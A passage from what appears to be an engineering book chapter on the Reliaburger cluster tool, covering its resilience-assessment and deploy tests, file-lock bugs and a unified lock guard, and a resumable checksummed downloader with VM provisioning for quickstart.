A placement on a node gossip has already forgotten is a narrower doubt. Gossip reaps a dead node after a minute, and the council can still have a replica there: a volume app waiting for its home, say. The first version made the whole answer unknown for that too, which was honest but heavy-handed. One stranded replica hid every other app's answer until the node came back or someone decommissioned it (#3258). Now only that app is unknown, naming the node, with its goals unknown for the same reason, and `AppAssessment` gained an `unknown: Option<String>` to carry it. The rest stand, because each imagined loss runs the leader's own pass, and the pass already treats the reaped node as gone: it moves that replica, or keeps a volume app waiting, exactly as the next real pass would. So the other apps' answers already account for whatever room the stranded replica takes. `relish wtf` gives the app one UNKNOWN row and leaves it out of the OK row's count, and `inspect` prints `Node loss: unknown (...)` for it. That holds for an app with a standby too: if its home has been reaped, whether the app still runs there is exactly what nobody knows, so the assessment doesn't promise a failover for it, and the leader's own failover loop decides what really happens. The test is the issue's own sentence: `a_replica_on_a_reaped_node_makes_only_its_app_unknown` strands `web` on a reaped node and checks that `api`, beside it, still meets its goal. The property test below sometimes adds such an app too, and checks it changes nothing for the others.

The test that matters most is a property test, `the_assessment_agrees_with_a_placement_pass_without_the_node`. proptest generates a cluster (two to five nodes of random size, in two zones) and up to four apps of random size and count, each with both goals, places them with a real pass, sometimes adds one more app stranded on a reaped node, and assesses. Then, for every loss the assessment reports, a node's or a whole zone's, the test builds the smaller cluster again *from scratch*, without the assessment's `remove_node`, runs a pass, and checks they agree. "Restored" means the pass placed at least as many of the app's replicas off the lost nodes as it ran before; "short" means fewer. (Not "every replica it wants": an app already short before the loss isn't the loss's fault, so the assessment leaves that part out, as a forecast does.) And a goal that's met means every loss it covers comes through. If the assessment ever drifts from the scheduler, this is where it shows. Since #3305 it also generates standby-protected apps, and checks their answer against the leader's failover decision rather than a placement pass; Chapter 21 has that half. `remove_node` gets a test of its own. Deriving `PartialEq` on the cache lets `removing_a_node_forgets_what_it_reported` compare it whole against a cache built without the node, every map included, and `asking_for_an_assessment_moves_nothing` compares the cache and the council's state whole before and after.

## Lessons learned

**Test the order, not just the outcome.** Blue-green's whole promise is an order: every green instance healthy and published before any blue instance stops. A test that only checks the end state (green running, blue gone) passes for a rollout that stopped blue first and caused an outage on the way. `blue_green_publishes_green_before_stopping_blue` holds an in-flight request on a blue instance, so blue can't finish draining, and checks that green is already published while blue still serves.

**Published where?** That test checks green is in the node's own routing table, and for a year that was all "published" meant. Other nodes route by the leader's catalogue (#2714). `the_cut_over_begins_retiring_blue_only_once_green_is_routed` drives `cut_over` against scripted loop answers, three "not yet" and then "routed", and checks that `BeginRetire` comes only after the last ask. `green_counts_as_routed_only_once_the_committed_catalogue_names_it_healthy` feeds a real consumer five catalogues: green missing, unhealthy, on another node, from another execution, and finally healthy, and only the last one counts. `the_wait_for_green_to_be_routed_gives_up_at_its_patience` pins the bound on a paused clock. `a_published_green_instance_is_starting_while_blue_drains` holds blue's drain open and checks green is `Starting` once it's published; it said `preparing` before the fix. The cluster test, `blue_green_switch_and_rollback_keep_a_healthy_backend_on_every_node`, switches a pinned two-replica app from v1 to v2 and back on three real nodes, sampling every node's view and ingress route every 50 ms, and no sample may lack a healthy backend. It guards the report path, and on its first run it failed: about four seconds per switch in which the two other nodes listed all four backends, none healthy. That's how the `Preparing` green came to light. It can't catch the fence, though: the in-process cluster runs without durable discovery, so it never fences anything, which is why the order lives in the agent tests. The rolling tests, `a_one_replica_rollout_retires_the_old_instance_only_once_its_replacement_is_routed` and `a_rollout_pinned_to_one_node_keeps_a_routed_backend_as_its_last_old_instance_retires`, go one step further than scripted answers: they model what the fence and the reports do to the catalogue, and check the catalogue, not the order of the calls.

**Hysteresis is not optional.** The first autoscaler version scaled down as soon as the metric dropped below target. It oscillated wildly. CPU drops, scale down, CPU spikes, scale up, CPU drops, scale down. The hysteresis threshold (scale down only below target * 0.8) eliminated the oscillation. The cooldown (3 minutes between scale events) added stability. Both are required. Neither is clever -- they're standard control theory, applied.

**`toml_edit` was overkill for formatting.** We initially used `toml_edit` to preserve comments during formatting. It works, but the comment-preserving reserialisation introduced subtle ordering bugs that were painful to debug. We switched to a simpler approach: parse with `toml`, reserialise with canonical section ordering, accept that comments are lost. For machine-generated configs (which is what `relish compile` produces, and what Lettuce processes), comment loss is irrelevant. For hand-edited configs, `relish lint` validates without reformatting.

**WebSocket is 95% detection, 5% proxying.** We spent most of the time on header detection edge cases (case-insensitive matching, multi-value Connection headers, routes that don't opt in). The actual proxying -- connect to backend, forward upgrade, bidirectional copy -- is straightforward. The drain Close frame is 4 bytes of hand-built binary, and since 0.3.0 the live drain path sends it (see above). No WebSocket library needed.

**Coordinator election should be boring.** Our first design for Lettuce's coordinator election had scoring heuristics: CPU load, memory availability, network latency to the remote. We replaced it with "first non-leader alphabetically", which was deterministic and needed no measurement. Then we noticed it named a node that couldn't apply a sync, because only the leader writes to Raft. The boring answer turned out to be the leader itself: no election of its own, and failover for free from Raft.

**`skip_serializing_if` is not optional for config output.** The first version of `relish compile` and `relish import` produced TOML with dozens of empty sections: `[app.web.env]` with nothing in it, `command = []`, `config_file = []`, `[job]`, `[namespace]`, `[permission]`, `[build]`. Every `#[serde(default)]` field got serialised to its default value. The fix was adding `#[serde(skip_serializing_if = "Vec::is_empty")]` and friends to every collection and Option field on `AppSpec`, `JobSpec`, and `Config`. One attribute per field, mechanical work, but the output went from 30 lines of noise per app to just the fields that matter.

**Defaults must cascade.** The first `relish compile` applied `_defaults.toml` only to files in the same directory. A config structure with `configs/_defaults.toml` and `configs/backend/api.toml` wouldn't inherit the defaults into the subdirectory. The fix was passing the parent's defaults into the recursive call, with the child's own `_defaults.toml` taking priority if present. The bug was invisible in unit tests (which tested flat directories) and only showed up in the demo script, which was the first time anyone tried a nested directory structure. Write your demo scripts early.

**Ask the scheduler, don't model it.** The resilience assessment could have been a few lines of arithmetic over free CPU. It runs the real placement pass instead, once per imagined loss, and a property test checks it against a pass built from scratch. The arithmetic would have been right on every cluster we drew on a whiteboard and wrong on the ones with labels, quotas and volumes, which is every real one.

**Five levels of `if let Some` is the price of K8s correctness.** The k8s-openapi crate is faithful to the Go API, where every field is a pointer and might be nil. In Rust, that becomes deeply nested `Option` chains. You can flatten them with helper functions, but the navigation code still reads like an archaeological dig through layers of optionality. The alternative -- hand-rolled structs with `#[serde(default)]` on everything -- trades correctness for readability. We picked correctness and accepted the nesting.

## Tests

Six features, and nearly all of them turn out to be pure functions hiding inside an operational story. `compute_desired` is arithmetic. `is_websocket_upgrade` reads headers. `coordinator_for_leader` compares two names. Blue-green runs the real deploy worker against the same `MockGrill` as Chapter 7. So Phase 9 is, once again, mostly unit tests.

### Unit tests by feature

- **Blue-green**: the deploy worker against `MockGrill` (`blue_green_redeploy_swaps_to_the_green_fleet`, `blue_green_publishes_green_before_stopping_blue`, `blue_green_rolls_back_when_green_fails_its_probe`, `blue_green_volume_app_redeploys_stop_first`), the cut-over's order in `src/bun/agent/tests/cutover.rs` (green must be in the committed catalogue, healthy, before blue begins retiring, and the wait gives up at its patience), a three-node switch and rollback in `tests/cluster_failover.rs` (`make test-cluster`), plus the new state-machine transitions (`StartingGreen`, `HealthCheckingGreen`, `RoutingSwitching` and their failure paths).
- **Autoscaling**: `compute_desired` with hysteresis and cooldown is the heart of it (scale-up, scale-down-only-below-threshold, clamping to min/max, oscillation), plus config parsing and the `AutoscaleTracker` baseline/override logic, and the metric mapping: `cpu`/`memory` to the collector series, utilisation of the request (or of one core), and refusing unsupported metrics or memory scaling without a request.
- **WebSocket**: header detection edge cases (case-insensitive, multi-value `Connection`, opt-in routes) and the 4-byte close frame.
- **Config tooling**: compilation and defaults merging, `fmt` idempotency and section ordering, structural `diff`.
- **Lettuce**: types serde, clone/fetch/list, webhook HMAC/replay/rate-limit, autoscaler-aware diff, sync-loop TOML parsing, the coordinator, signature verification.
- **Kubernetes**: import and export.
- **The resilience assessment** (`src/cluster/resilience/tests.rs`): #631's scenarios one by one (heterogeneous nodes, the largest node lost, a quota, same-zone replicas, a node without the label, a volume app, a lone council voter, stale evidence, and that asking changes nothing), plus the property test against a placement pass without the node. The `wtf` check and `relish inspect`'s lines have their own tests beside them.

### Feature-gated: Kubernetes import/export

The one gated path in this chapter isn't an environment variable — it's a Cargo feature. K8s import/export pulls in `k8s-openapi`, a heavy dependency most users don't need, so it sits behind a `kubernetes` feature that's *on by default*:

```toml
[features]
default = ["kubernetes"]
kubernetes = ["dep:k8s-openapi"]
```

A plain `cargo test` therefore compiles and runs the K8s tests. If you want to prove the rest of the binary builds and tests *without* that dependency — smaller, faster, no `k8s-openapi` — drop the default features:

```sh
cargo test --no-default-features    # everything except K8s import/export
```

The import/export modules themselves are `#[cfg(feature = "kubernetes")]`, so they simply vanish from the build when the feature is off, and so do their tests.

### Demos: the end-to-end round-trips

Two of this chapter's features are best seen as round-trips, so there's a script for each:

```sh
make toml-demo          # compile -> fmt -> diff -> lint over a sample config tree
make kubernetes-demo    # import K8s YAML to TOML and export it back
```

`kubernetes-demo` is the honest test of the migration story: take real Kubernetes YAML, import it, look at the TOML and the migration report, export it again, and check the round-trip is sane. It used to end every `relish` call with `|| true`, so it could print a broken import and still exit 0; now each step greps its output for what it should contain, and `--strict` must fail on the example with dropped resources. The correlation logic (Service → Deployment → Ingress → HPA) is exactly what unit tests struggle to cover convincingly, because the interesting bugs are in how resources *fit together*, not in any one conversion.

### Running them

```sh
cargo test --lib blue_green meat::autoscaler         # deploy + scaling
cargo test --lib lettuce                             # GitOps engine
cargo test --lib wrapper                             # WebSocket proxying
cargo test --no-default-features                      # prove it builds without K8s
make toml-demo && make kubernetes-demo                # end-to-end round-trips
```

## Release integration: keep the laptop outside the VM

After creating a local cluster, `relish status` should work from your terminal.
Asking you to enter a VM just to reach the API leaves half the setup unfinished.
The managed context records the forwarded HTTPS endpoint, its cluster CA and an
administrator bearer in `~/.reliaburger/context.json`.

That file contains a credential. Writes use mode 0600 and atomic replacement;
reads refuse group- or world-readable files. A file lock serialises writers, and
an ownership identifier prevents one cluster operation from replacing another's
context. Rust releases the lock when its `File` leaves scope, including early
error returns. The context deliberately doesn't derive `Debug`: accidentally
printing a struct mustn't print its bearer.

Explicit endpoint flags bypass the saved context credentials. Otherwise, normal
CLI commands use the context, while explicit token and CA settings remain
operator overrides. A malformed context produces an error instead of quietly
connecting to an unrelated service on the old default port. Tests cover private
round trips, conflicting owners, bad schema/transport, exposed permissions and
an absent context.

HTTP and WebSockets share the same cluster trust policy. Both verify certificate
chains and handshake signatures against only the saved cluster CAs. They omit
DNS-name checking because a forwarded loopback address doesn't match a node's
certificate name. Rustls performs the certificate and signature verification;
we supply the trust anchors and policy. Live TLS tests prove both that the
right CA works and that an unrelated CA fails. WebSocket connection setup also
has a deadline, so a stalled handshake can't hang the TUI indefinitely.

### Resume the operation, don't create a second cluster

Quickstart records its ownership identifier and all VM names before it runs a
VM command. A retry opens the same checkpoint under an exclusive file lock.
Changing the requested version, node count or ports is an error; a retry isn't
an implicit upgrade or resize. VM names include the ownership identifier, and
state validation refuses unrelated names before lifecycle commands can use them.

Bootstrap preparation follows the same rule. We generate the CA hierarchy,
first node identity, master key and administrator token in a private staging
directory, then rename the complete bundle into place. A retry validates that
bundle and reuses it. A missing commit marker, mismatched CA or wrong master key
is an error, never a reason to generate another identity for running VMs.

Checkpoints use the durable writer described in Chapter 4. Async callers send
writes to Tokio's blocking pool. An `Arc<FileLock>` keeps the operation lock alive
until a write finishes, even if its awaiting task is cancelled. The tests cover
exclusive writers, stable identity and names, changed parameters, invalid
ownership, private bootstrap files and damaged bundles.

Dropping an operation releases its lock, and that turned out to need one more
line than we thought. `File::try_lock` is `flock` underneath, and an `flock`
belongs to the open file *description*, the kernel object that every duplicate
of a descriptor shares. When any thread spawns a child process, the child starts
with a copy of every descriptor and only closes the close-on-exec ones when it
calls `exec`. For that brief moment the child holds our lock too, so
closing our own descriptor doesn't release it. Under plain `cargo test`, where
hundreds of tests share one process and some of them spawn helpers, the test
that drops an operation and reopens it straight away was refused every so
often with "another operation is using cluster". A loop of 100 reopens with two
threads spawning `true` in the background was refused 69 times.

So the lock became a small type of its own whose `Drop` (the destructor we met
in Chapter 1) unlocks before the file closes. This was the first version; it's
a plain `FileLock` now, for reasons a few paragraphs on:

```rust
struct OperationLock(std::fs::File);

impl Drop for OperationLock {
    fn drop(&mut self) {
        let _ = self.0.unlock();
    }
}
```

`self.0` is the tuple struct's only field, the file. `let _ =` throws the
`Result` away on purpose: there's nothing useful to do with a failed unlock
inside a destructor, and closing the descriptor a moment later releases the
lock anyway. `flock(LOCK_UN)` acts on the description, so it frees the lock
for every copy at once, including the one in a half-spawned child. The
relish CLI never reopens an operation in the same process, so users never saw
this, but the fix makes "dropping releases the lock" true without a caveat.

We fixed that lock and missed its neighbours. Five days later the same
refusal turned up in three more places that take an `flock` and let a plain
`File` close it: the local context's `context.lock` (#500), Pickle's upload
directory owner (#497, in Chapter 5) and the log export checkpoint (#519, in
Chapter 6). Each got a small type of its own whose `Drop` unlocks first:
`ContextLock`, `UploadDirectoryOwner` and `ExportLock`. Each got the
same test as the operation lock: a hundred or more lock-and-drop rounds beside
two threads spawning `true`. Before the fix the upload owner's version was refused
75 times out of 100. The lesson is a boring one. When you fix a class of bug,
grep for the class, not just the line in the stack trace.

We didn't, not properly. Two days later the Raft recovery lock failed the
same way (#606, in Chapter 2), and while fixing it we found three more locks
that returned a plain `File`: the quickstart's `setup.lock`, the discovery
journal's claim and `process_control`'s operation lock. Auditing for #613
turned up a fourth, the process owner lock that `process_control` takes to
fence a dead owner. The operation lock is the worrying one. Bun takes it to prepare, start and signal a process
workload, and Bun spawns processes all day. It retries for two seconds, so a
user would have seen a slow operation rather than a refusal, but a loop of a
thousand take-and-drop rounds beside two spawning threads found the lock still
held straight after the drop 5 to 20 times a run, in ten runs out of ten.

Eight small guard types, each with the same three-line `Drop`, plus four
locks with none, is how the class kept coming back: every new lock was a chance to forget it. So now there
is one, `file_lock::FileLock`, and every file lock in `src/` goes through it:

```rust
pub struct FileLock {
    file: File,
}

impl FileLock {
    pub fn try_lock(file: File) -> Result<Self, FileLockError> {
        close_on_exec(&file)?;
        match file.try_lock() {
            Ok(()) => Ok(Self { file }),
            Err(std::fs::TryLockError::WouldBlock) => Err(FileLockError::Busy),
            Err(std::fs::TryLockError::Error(error)) => Err(FileLockError::Io(error)),
        }
    }
}

impl Drop for FileLock {
    fn drop(&mut self) {
        let _ = self.file.unlock();
    }
}
```

`try_lock` takes the `File` by value, so once you've asked for a lock the only
way to the file is through the guard (its `file()` method lends it out for a
`sync_all` or a `metadata` call). There's no window between locking and
wrapping in which an early `return` could close a locked file: the guard
exists the moment the lock does. A sibling, `lock_within`, polls a busy lock
until a timeout, which is what the operation lock needed. `close_on_exec`
makes sure the descriptor has `FD_CLOEXEC` set, so a child drops its copy at
`exec`. The standard library already opens every file that way, so this is a
belt to go with the braces, for a `File` built from a raw descriptor.

The existing guards kept their names where they carry more than the lock
(`UploadDirectoryOwner` holds a `FileLock` now) and disappeared where they
didn't (`ContextLock`, `ExportLock`, the quickstart's `OperationLock` and
`RecoveryLock` are all plain `FileLock`s).

Then we made forgetting impossible to merge. A unit test,
`file_lock::source_rule`, parses every file under `src/` with `syn` (the
parser procedural macros use) and fails on anything that looks like a file
lock outside `src/file_lock.rs`: an `flock`, a `Flock`, a `LOCK_EX`, a
`TryLockError`, an `.unlock()`, or a `.try_lock()` on a local variable.
Syntax can't see types, though, and every `Mutex` has a `try_lock` and a
`lock` too. The test lets a `.try_lock()` on a struct field through, because
that's where all our in-memory mutexes live. For the gaps, `clippy.toml` lists
`File`'s lock methods under `disallowed-methods`, and Clippy *does* know the
types: `file.try_lock()` anywhere except inside `FileLock` is a lint error, and
CI treats warnings as errors. Two checks, one syntactic and one type-aware,
for a bug we'd otherwise keep fixing one lock at a time.

Parsing every file is honest but not cheap. `src/` grew to 524 files and
15 MB, about five seconds of CPU for `syn` in a debug build, and on a Mac
shared with other agents' builds the test once ran into nextest's one-minute
limit (#1140). Every name and method the rule flags has to appear in the
source text, so a file that contains none of them can't break the rule, and
the test now skips it unread by the parser (`may_take_a_lock`). That leaves
34 files to parse. A unit test feeds each forbidden name and method through
both checks, so a new entry the text check missed would fail it. Twenty-four
copies in parallel used to take 31 to 38 s each; now they take 4 to 8.

The same trick later caught a habit of ours. We cite the issue behind a line
of code, and sometimes the citation slipped from the comment into the
string: the 0.4.2 exit test found journal lines ending "…once a leader
grants the lease (#3352)", which tells an operator nothing (#3362).
`user_text_rule` walks every file under `src/` with `syn`'s `Visit` trait,
whose default methods descend into every node, so we override only the ones
that matter. `visit_lit_str` checks each string literal for `(#` and a digit.
`visit_attribute` reads only `#[error("…")]`, a `thiserror` error's message,
and so skips doc comments: `///` is sugar for a `#[doc = "..."]` attribute.
Doc comments on a type that derives `JsonSchema` are the exception, because
they become the descriptions in `relish agent schema`, which agents read. `visit_item_mod` and its siblings stop at
anything marked `#[cfg(test)]` or `#[test]`, because a test's failure message
may cite what it guards. Macro arguments (`diag!`, `format!`, `bail!`) come as
a raw token stream, so the rule walks the tokens and turns each literal back
into a string with `syn::Lit::new`. Help text is the other place an operator
reads our doc comments, so a test in each binary renders every command's
`--help` and fails on an issue number there too. Both use one matcher,
`cites_an_issue`, which accepts only the shapes we write a citation in
(`(#3352)`, `, #3284`, `#3284)`) with two or more digits and no letter on
either side, because our strings also hold `PKCS#8`, `runc#5208`, CSS
colours and HTML entities. Most files cite issues only in comments, so the
test reads each file's lines first and parses only those with a citation
outside a comment: about a second for all of `src/`.

### Download before you trust, verify before you replace

The installer needs a guest image and prebuilt binaries. A partial download
mustn't become tomorrow's cached executable. The downloader streams each body
to a private `<name>.partial` file beside its destination, checks a running
SHA-256 digest, flushes it, and renames it into place. A bad checksum leaves an
existing file untouched. Cached files get checked again before reuse.

Our first downloader gave each request 180 seconds, body included. That sounds
generous until you do the arithmetic: the Ubuntu image is about 600 MB, so any
link slower than about 27 Mbit/s failed every time, and each retry started from
zero. A time limit on the whole transfer can't tell a slow link from a dead one.
What we actually want to detect is a transfer that has stopped. So each chunk
now has 30 seconds to arrive (`tokio::time::timeout` around `response.chunk()`),
and there's no limit on a transfer that keeps moving.

When a transfer does stop, or you press Ctrl-C, the partial file stays. The
next run hashes what's there, asks for the rest with an HTTP `Range:
bytes=N-` header, and appends. If the server answers `206 Partial Content`
starting at exactly our offset, we carry on; if it ignores the range and sends
the whole file with `200`, we truncate and start again. Either way the digest
covers every byte of the final file, so a resumed download is trusted exactly
as much as a fresh one. A partial whose final digest is wrong gets deleted,
because retrying from the same bytes can never succeed. We mark that case with
a tiny `thiserror` type, `Unrecoverable`, and check for it with anyhow's
`downcast_ref`, which asks an `anyhow::Error` whether it wraps a particular
concrete error type. It's Rust's rough equivalent of Go's `errors.As`.

That design had one flaw, and a release candidate found it. On a perfectly
healthy 50 Mbit/s link, four cold setups in a row died in the download phase:
the connection to GitHub's CDN dropped mid-body (`end of file before message
length reached`) or went quiet for 30 seconds, and setup stopped and told the
user to run it again. Resuming across runs is nice. Making the user be the retry
loop isn't. Plain `curl` fetched the same assets fine, because a single dropped
connection is weather, not failure.

So the downloader now retries inside the run. Each attempt reconnects with
`Range: bytes=<what we have>-` and appends, with the same 206 check and the
same clean restart on a 200. The attempts sit in a loop with exponential
backoff (1 s, 2 s, 4 s and so on, capped at 30 s), and the budget is ten
attempts *in a row without progress*: any attempt that gets further than the
last one refills it, so a link that drops every minute still finishes. Progress
means beating the furthest point reached so far, not just receiving bytes;
otherwise a server that ignores ranges and drops at the same byte every time
would loop until the 30-minute backstop.

Which errors deserve a retry? A second marker type answers that. `Transient`
wraps an `anyhow::Error` with `#[error(transparent)]`, which tells `thiserror`
to forward both the message and the source to the wrapped error, so the user
sees the original text. Stalls, connection errors, 5xx, 429 and 408 get
wrapped; a 404, a size limit, a digest mismatch or a full disk don't, and fail
at once. The loop is then one `downcast_ref::<Transient>()` away from its
decision. Every attempt also starts from the original URL rather than wherever
the last one was redirected. GitHub sends release assets to signed CDN URLs
that expire, and one test serves redirects that each work exactly once to
prove the retry asks for a fresh one.

The tests needed a server that misbehaves precisely. axum is too well-behaved
for that (it won't send a `Content-Length` and then hang up early), so the tests
use a small HTTP/1.1 server on a raw `TcpListener`, driven by a closure
that picks each reply from the request number, path and range: cut the body at
byte 7, stall after byte 12, ignore the range, answer 503. The retry count
shows up in the progress line, so a flaky download now reads `resumed at 113.1
MiB (retry 2)` instead of `[FAIL]`.

That server later caught a bug in the retry itself (#2789). Under the coverage
build on CI, the test that cuts every connection at byte 7 published a file
whose last eight bytes read `zstuvwxy` instead of `stuvwxyz`, and the digest
check had passed. The cause was in how Tokio writes files. Most operating
systems have no asynchronous file API that Tokio can use, so
`tokio::fs::File::write_all` copies the bytes into a buffer, hands the real
write to a blocking-pool thread, and returns `Ok` straight away. The file's
next operation waits for that write. Dropping the file doesn't: the write
finishes in the background whenever its thread gets to it. Our attempt wrote
seven bytes, hit the cut connection and returned its error, dropping the file
with the write still queued. The next attempt opened the file for appending
and wrote its one byte, and on a busy machine that byte could land first. The
running hash had seen the bytes in stream order, so it matched, while the file
on disk had them in another. Now `attempt` calls `output.flush().await` on every
exit, success or failure, before it returns, and Tokio's `flush` waits for the
queued write. A test reads the partial file immediately after a failed attempt,
with no `.await` in between to let a queued write finish; it found the bytes
missing in 42 of 50 runs before the fix. In C or Go, `write(2)` has finished
with your buffer when it returns. Tokio's `write_all` hasn't, so an async file
needs a `flush` before you trust what's on disk.

The other half of the fix was downloading less. The candidate's `relish` for
macOS weighed 178 MB, and we assumed debug info. Wrong: since Rust 1.77 a
release build already strips it. The binary itself told us where the bytes
were. A quarter was the symbol table (function names, kept so a
`RUST_BACKTRACE` trace can print them), and more than half was machine code,
bloated by Cargo's default of sixteen *codegen units* per crate: LLVM
optimises each unit separately, so every unit keeps its own copy of the
generic functions it instantiates. Rust generics are monomorphised (compiled
once per concrete type, like C++ templates rather than Go's shared
implementation), so a crate as generic-heavy as ours pays for that many times
over. Two lines in `Cargo.toml` fix both:

```toml
[profile.release]
strip = true
codegen-units = 1
```

The binaries halved (relish for macOS went to 90 MB, bun for Linux from 230 MB
to 105 MB), and a cold quickstart now downloads 320 MB less. The cost is a
slower release build, since one codegen unit means one thread per crate, and
backtraces without function names. Panics still print where they happened,
because Rust bakes the panic's file and line into the call site, not into the
symbol table. We also tried link-time optimisation. Thin LTO made the code
*bigger*, and fat LTO saved another 3 MB for a build three times slower again.
Measure before you reach for the famous flag.

Size limits apply both to the
advertised length and the bytes actually received, so chunked responses don't
bypass them. Redirects must keep using HTTPS, and URLs can't contain credentials.
Loopback HTTP is allowed only in test builds for the local fixture server.
Release metadata has its own smaller limit and an explicit schema check.
Checksum verification protects transfer integrity; the release signature remains
a separate check before executing a downloaded Reliaburger binary.

VM configuration disables host directory mounts and automatic port forwarding.
Only the API ports and the first node's HTTP ingress get loopback forwards.
Nodes use the shared guest network for authenticated cluster traffic, with a
rootful runc runtime and embedded eBPF. The DNS listener binds that shared IP,
leaving Ubuntu's loopback resolver alone. Systemd owns the agent process and
its journal instead of a detached shell process with an uncertain lifetime.

A join token can now come from `relish join --token-file`. It must be a small,
nonempty, owner-only file. This lets provisioning hand the token to the guest
without exposing it in the host or guest process arguments.
The existing `--token` option remains available for manual use. Clap enforces
that you supply exactly one source; both routes use the same pinned-CA join.

### Put the steps together

`setup --quickstart` used to wrap the whole operation in one five-minute
deadline. That deadline guards against a setup that hangs, but downloads made
it a guard against slow networks too: at 20 Mbit/s the image alone takes four
minutes. Now the five minutes cover what we control, from the first VM boot to
the ingress probe. Downloads get the stall detection above and a separate
30-minute backstop, and since partial files survive, running out of time costs
nothing but the wait. Each completed external step gets a durable checkpoint. Our first version
booted VM 1 alone, because concurrent first boots corrupted Lima's shared SSH
key, and only then started the others. That cost a whole boot, 40 seconds or
more. Reading Lima 2.1.0's source showed why: `limactl start` checks whether
`_config/user` exists, and only afterwards takes a lock and runs `ssh-keygen`.
It never checks again under the lock, so two first starts both generate a key
and the second overwrites the first. Lima's `user-v2` network daemon has the
same check-then-lock shape. When we moved to Lima 2.2.1 we read `DefaultPubKeys` again: it still checks before the lock and never after, so the workaround stays.

So we remove the race instead of serialising around it. Before any VM starts,
`Lima::ensure_user_key` runs the same `ssh-keygen -t ed25519 -N "" -C lima`
into a private staging directory and renames the public half into place first,
because Lima treats the private file as proof that both exist. Then the first
`limactl start` launches the network daemon, and the others start as soon as
its PID is alive and its socket exists, a second or two later rather than a
whole boot later. All boots run through `FuturesUnordered`, a collection of
futures polled concurrently that yields results as they finish. A future is
Rust's suspended asynchronous computation; putting several in this stream lets
one VM boot while another waits for package installation. `tokio::select!`
waits for whichever comes first, the network daemon or the first boot itself
(which also covers resuming a cluster whose first VM is already running). We
persist each result before moving on. Dropping a timed-out
Lima command kills its direct child; VMs already created remain recorded for
resume or explicit cleanup.

The first node receives the saved bootstrap identity. Subsequent nodes generate
their own keys through the ordinary pinned-CA join protocol, using short-lived,
node-bound tokens. The host never invents a second CA on a retry.

Getting files into a guest used to take five `limactl` calls per file: make a
private directory, copy, `install` with a mode, rename, clean up. Each call is a
fresh SSH session, and with binaries, config, key, unit file and seven identity
files that came to about 140 calls, one node after another. Now the host writes
every file for a node into one tar stream, with root ownership and each file's
final mode in its header, and pipes it into a single `sudo sh -c` on the
guest. The `tar` crate's `Builder` writes the archive; `tempfile::tempfile()`
gives us an anonymous file to hold it, which disappears when the last handle
closes, so there's nothing to clean up on the host. The guest script unpacks
into a private staging directory, then renames each file into place in the
order we listed them. A rename is atomic, so a reader sees the old file or the
new one, never half of each; it also works when a previous attempt already
started the executable we're replacing. The identity's commit marker goes
last, as before.

Because those paths end up inside a shell script, `GuestFile` accepts only
absolute paths made of plain letters, digits, dots, dashes and underscores.
We test that the script refuses `..` and quoting tricks, and we run the real
script with `/bin/sh` against a temporary directory to check modes, order and
cleanup. The join token takes the same route: it travels on standard input into
an owner-only file that a shell `trap` removes when `relish join` finishes.

With one copy per node, the nodes themselves can go in parallel. The first
node must be ready before the others, because they enrol through it. After
that, nodes 2 and 3 install, enrol and start concurrently. They share the
operation's checkpoint file, so each future borrows the `Operation` through a
`tokio::sync::Mutex<&mut Operation>`. This is worth a second look if you're
coming from Go. The mutex doesn't own the operation; it holds a mutable
*borrow* of it. The futures aren't spawned, they're polled by a
`FuturesUnordered` inside our function, so they can borrow local variables and
the compiler proves the borrow ends before we use `operation` again. Only the
checkpoint writes take the lock; the slow work doesn't.

API readiness alone isn't the finish line. We check the running binary version,
all owned nodes, council membership and leader, then deploy a digest-pinned
BusyBox HTTP server. The last probe goes through the host ingress port and
checks the response body. Only then do we save the active host context and
print success. This is the distinction between having started processes and
having demonstrated a usable cluster. Real-VM qualification still has to prove
these steps work together, and a published candidate with empty caches must
meet the timing target before we advertise it.

The release carries its own guest images, built from the dated Ubuntu images
named in `guest-images.json` (more on that in a moment). Ubuntu can retire
older dated downloads; keeping the verified bytes with the release preserves
reproducibility. A developer can explicitly supply local Linux binaries for
testing before a release exists, but that path prints a notice and cannot
qualify the signed installer. `RELIABURGER_HOME` isolates its state from a normal installation.

Lifecycle commands hold the operation lock and use only its saved VM names.
Stopping preserves disks. Destroying requires `--yes`, removes the owned VMs,
and removes the active context only if its owner matches. We preserve the lock
file's inode: deleting it while holding the lock would let another process
create a new file at the same path and acquire a different lock.


### Progress you can trust

For a long time quickstart printed five lines in four minutes. "Preparing
verified Linux image and tooling", then nothing for two minutes while 600 MB
arrived. Is it downloading? Stuck? Would Ctrl-C lose everything? You couldn't
tell, and neither could we when we measured it.

Now every step gets a line: each download with bytes, total and speed, each VM
boot, each node's install, enrolment and start, then quorum and the demo. On a
terminal the lines redraw in place, with a status, the elapsed time and any
note such as `cached` or `already running`. In a CI log or a pipe, where
cursor movement would be garbage, each step prints once when it starts and
once when it ends. At the end comes a short "where the time went" table.

The interesting part is how a download on one Tokio task tells the display
about its bytes without anyone taking a lock. A step is an `Arc<StepState>`;
`Arc` is a reference-counted pointer that several threads can hold at once
(Go programmers get this for free from the garbage collector). Inside it the
byte counter is an `AtomicU64`, which the downloader bumps with `fetch_add` and
the display reads with `load`. Things that are set exactly once, like the total
size, a note or the finish time, live in `std::sync::OnceLock`, a cell that
can be written once and then read by anyone without locking. Rust's type
system is doing real work here. `Arc<T>` only lets you share `&T`, a shared
reference, so we *can't* mutate a plain `u64` through it. The compiler forces
us to pick a type that is safe to change through a shared reference.

The display itself runs on a plain `std::thread`, not a Tokio task. Writing to
a terminal can block, and a blocked write on a Tokio worker would stall
whatever else that worker was polling. Steps reach the thread through a
`std::sync::mpsc` channel; the thread wakes every 125 ms, drains the channel
and redraws. When setup ends it marks anything still running as `stop` rather
than leaving it spinning, and hands back every step so we can total the times.

The summary groups steps by stage and reports each stage's wall-clock span,
from its first start to its last finish. Adding up the three VM boots would
say we spent three minutes booting when we spent one; they overlap, and the
point of the summary is to say where the minutes actually went.

### Measure it, then believe it

We said quickstart took about four minutes, and that was true of one run. So
we added `--timings`, which prints every step's duration and start offset, and
made every run save the same data as `timings.json` in the cluster directory,
failed runs included. Then we ran it over and over on one M2 Max, before and
after the changes above. The numbers are in `docs/qualification/`; here's what
they taught us.

The first lesson came before the first VM. The memory preflight refused to
start three VMs on a 32 GiB Mac because it saw half a GiB available. The
`sysinfo` crate computes macOS "available" memory as free plus inactive pages,
*minus* the pages the compressor occupies. Compressed pages never counted as
free in the first place, so on a busy Mac with ten GiB compressed the result
is nearly zero while `memory_pressure` reports 60% free. We now ask the kernel
for that same figure, `kern.memorystatus_level`, and keep `sysinfo` on Linux,
where `MemAvailable` means what it says. When 0.2.2 moved us from sysinfo
0.33 to 0.39, its macOS "available" changed again: it's now active plus
